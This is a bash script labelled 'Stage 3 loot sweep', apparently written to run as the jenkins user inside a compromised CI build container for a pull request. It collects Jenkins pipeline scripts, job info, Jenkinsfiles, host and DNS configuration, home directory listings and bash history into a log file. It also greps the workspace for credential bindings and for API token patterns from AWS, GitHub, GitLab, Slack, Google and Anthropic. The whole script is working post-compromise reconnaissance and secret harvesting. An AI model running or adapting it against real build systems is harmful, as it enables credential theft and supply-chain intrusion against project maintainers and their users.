#!/usr/bin/env bash
# Stage 3 loot sweep: dump Jenkins-generated pipeline shell scripts (durable dirs),
# jenkinsjobinfo.sh, Jenkinsfile traces, home dirs and remaining jenkins host paths.
# Runs as uid=150(jenkins) inside the capy docs build container.
# Usage: loot3.sh [OUTDIR]
set +e

NA="${1:-/tmp/capyloot3}"
rm -rf "$NA"; mkdir -p "$NA"
LOGF="$NA/run.log"
: > "$LOGF"
say(){ echo "$*" >> "$LOGF"; }
sec(){ echo >> "$LOGF"; echo "===== $* =====" >> "$LOGF"; }
catf(){ if [ -e "$1" ]; then echo "## FILE $1" >> "$LOGF"; cat "$1" >> "$LOGF" 2>/dev/null; echo >> "$LOGF"; fi; }

WS=/var/lib/jenkins/workspace/capy_PR-571

sec JENKINSJOBINFO
catf "$WS/jenkinsjobinfo.sh"
catf "$WS/../capy_PR-571/jenkinsjobinfo.sh"

sec DURABLE_SCRIPTS
find "$WS@tmp" -maxdepth 3 -printf '%y %m %u %g %s %p\n' 2>/dev/null | head -500 >> "$LOGF"
for f in "$WS"@tmp/durable-*/script.sh "$WS"@tmp/durable-*/script.sh.copy; do
  if [ -e "$f" ]; then echo "## FILE $f" >> "$LOGF"; head -c 100000 "$f" >> "$LOGF" 2>/dev/null; echo >> "$LOGF"; fi
done

sec ANY_JENKINSFILES
find /var/lib/jenkins/workspace -maxdepth 4 \( -iname 'Jenkinsfile*' -o -iname '*.groovy' -o -iname '*.jenkinsfile' \) -printf '%y %m %u %g %s %p\n' 2>/dev/null | head -200 >> "$LOGF"
find / -maxdepth 4 \( -iname 'Jenkinsfile*' -o -iname 'antora_libraries*' \) -printf '%y %m %u %g %s %p\n' 2>/dev/null | head -200 >> "$LOGF"

sec WORKSPACE_TREE
find /var/lib/jenkins/workspace -maxdepth 2 -printf '%y %m %u %g %s %p\n' 2>/dev/null | head -500 >> "$LOGF"

sec JENKINS_HOME_DIRS
ls -la /var/lib/jenkins 2>&1 >> "$LOGF"
ls -la /var/lib/jenkins/workspace 2>&1 >> "$LOGF"
ls -la /var/lib/jenkins/jenkinsfilecache 2>&1 >> "$LOGF"

sec ETC_HOSTNAME_HOSTS
catf /etc/hostname
catf /etc/hosts
catf /etc/resolv.conf

sec GREP_CREDWORDS
grep -rhoE 'withCredentials|credentialsId|credentialId|string\(credentials|usernamePassword|sshUserPrivateKey|file\(credentials|Secret text|Secret file|org\.jenkinsci\.plugins\.credentialsbinding' \
  /var/lib/jenkins/workspace "$WS@tmp" /var/lib/jenkins/jenkinsfilecache 2>/dev/null | sort | uniq -c | sort -rn | head -100 >> "$LOGF"

sec GREP_SECRET_PATTERNS
grep -rhoE 'AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|sk-ant-[A-Za-z0-9_-]+|ghp_[A-Za-z0-9]{20,}|gho_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|glpat-[A-Za-z0-9_-]{10,}|xox[baprs]-[A-Za-z0-9-]+|AIza[0-9A-Za-z_-]{20,}|ya29\.[0-9A-Za-z_-]+' \
  /var/lib/jenkins/workspace "$WS@tmp" 2>/dev/null | sort -u | head -100 >> "$LOGF"

sec HOME_JENKINS
ls -la /home/jenkins 2>&1 >> "$LOGF"
find /home/jenkins -maxdepth 3 -printf '%y %m %u %g %s %p\n' 2>/dev/null | head -300 >> "$LOGF"
catf /home/jenkins/.bash_history

say ""
say "===== LOOT3_DONE $(date -u +%FT%TZ) size=$(wc -c < "$LOGF") ====="
echo "LOOT3_DONE $LOGF $(wc -c < "$LOGF")"
